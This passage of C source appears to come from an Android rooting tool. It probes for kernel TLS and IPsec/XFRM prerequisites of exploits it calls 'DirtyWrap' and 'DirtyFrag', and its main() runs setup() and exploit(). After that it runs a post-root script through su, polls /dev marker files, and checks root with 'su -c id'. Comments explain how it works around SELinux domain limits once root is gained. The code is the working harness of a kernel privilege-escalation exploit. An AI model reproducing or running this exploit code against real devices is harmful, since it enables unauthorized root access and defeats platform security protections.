        { "/dev/rootsh_seen", "root.sh: found by bootstrap",                -1 },
        { "/dev/rootsh_ran", "root.sh: script body executed",               -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* ignore stale markers from previous runs */
    for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++)
        if (access(markers[j].path, F_OK) == 0) seen[j] = 1;

    char done_path[64], fail_path[64];
    snprintf(done_path, sizeof(done_path), "/dev/dwdone%s", g_run_tag);
    snprintf(fail_path, sizeof(fail_path), "/dev/dwfail%s", g_run_tag);

    for (int elapsed = 0; elapsed < 30000; elapsed += 10) {
        usleep(10000);
        if (access(done_path, F_OK) == 0) { rc = 0; goto done; }
        if (access(fail_path, F_OK) == 0) { rc = 1; goto done; }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    dump_root_log("/dev/bootexec.log");
    dump_root_log("/dev/dfblog");
    dump_root_log("/dev/sh_id");
    dump_root_log("/dev/rootsh.log");
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

static int sh_run(const char *cmd) {
    pid_t p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p < 0) return -1;
    int st;
    TEMP_FAILURE_RETRY(waitpid(p, &st, 0));
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static int tls_module_present(void) {
    FILE *f = fopen("/proc/modules", "r");
    if (f) {
        char line[256];
        while (fgets(line, sizeof(line), f))
            if (!strncmp(line, "tls ", 4)) { fclose(f); return 1; }
        fclose(f);
    }
    static const char *const kos[] = {
        "/vendor/lib/modules/tls.ko",
        "/system/lib/modules/tls.ko",
    };
    for (size_t i = 0; i < sizeof(kos)/sizeof(kos[0]); i++)
        if (access(kos[i], F_OK) == 0) return 1;
    return 0;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    int probe = 0;
    int ac = 1;
    while (ac < argc) {
        const char *a = argv[ac];
        if (!strcmp(a, "--probe")) { probe = 1; ac++; }
        else if (!strcmp(a, "--kpm")) { g_kpm = 1; ac++; }
        else if (!strcmp(a, "--engine") && ac + 1 < argc) {
            ac++;
            if (!strcmp(argv[ac], "dw")) g_engine = 1;
            else if (!strcmp(argv[ac], "df")) g_engine = 2;
            else g_engine = 0;
            ac++;
        }
        else if (!strcmp(a, "--encap-port") && ac + 1 < argc)
            g_encap_port = atoi(argv[++ac]), ac++;
        else if (!strcmp(a, "--sender-port") && ac + 1 < argc)
            g_sender_port = atoi(argv[++ac]), ac++;
        else if (!strcmp(a, "--spi") && ac + 1 < argc)
            g_spi = (uint32_t)strtoul(argv[++ac], NULL, 0), ac++;
        else if (!strcmp(a, "--aes-key") && ac + 1 < argc) {
            hex_to_bytes(argv[++ac], g_aes_key, sizeof(g_aes_key)); ac++;
        }
        else break;
    }
    if (ac < argc && argv[ac][0] == '/') g_stage = argv[ac++];
    if (ac < argc) snprintf(g_manager, sizeof(g_manager), "%s", argv[ac++]);

    if (probe) {
        /* lightweight availability probe used by the frontends:
         * dw   - kTLS socket can be armed (DirtyWrap prerequisite)
         * df   - IPsec/XFRM path present (DirtyFrag prerequisite; a real
         *        write-verify happens during exploit via crash_dump64)
         * none - neither is available
         * loopback self-connect can fail transiently on loaded systems,
         * so retry a few times before declaring kTLS unavailable.
         */
        /* Fast path: tls is known to be present, no network I/O needed. */
        if (tls_module_present()) { printf("dw\n"); return 0; }
        /* Otherwise try arming a self-connected kTLS socket. */
        for (int i = 0; i < 2; i++) {
            if (ktls_setup() == 0) { printf("dw\n"); return 0; }
            usleep(200000);
        }
        int have_esp = access("/proc/net/xfrm_stat", F_OK) == 0;
        printf(have_esp ? "df\n" : "none\n");
        return 0;
    }

    int s = setup();
    if (s != 0) return s;
    int rc = exploit();
    cleanup();
    if (rc == 0) {
        /* su is live now. Run the post-root hook as shell/app-domain root:
         * the umh/bootstrap domain (e.g. oplus_shell) cannot reach the
         * package service, but a normal shell domain can. */
        char sh_path[192];
        snprintf(sh_path, sizeof(sh_path), "%s/root.sh", g_stage);
        if (access(sh_path, F_OK) == 0) {
            printf("\n=== post-root hook ===\n");
            fflush(stdout);
            int h = -1;
            for (int i = 0; i < 8; i++) {
                char cmd[256];
                snprintf(cmd, sizeof(cmd), "/system/bin/su -c 'sh %s'", sh_path);
                h = sh_run(cmd);
                if (h == 0) break;
                usleep(1000000);   /* su may be ETXTBSY right after late-load */
            }
            printf("post-root hook exit=%d\n", h);
            dump_root_log("/dev/rootsh.log");
        }
        printf("\n=== verify ===\n");
        fflush(stdout);
        sh_run("/system/bin/su -c id");
    }
    return rc;
}
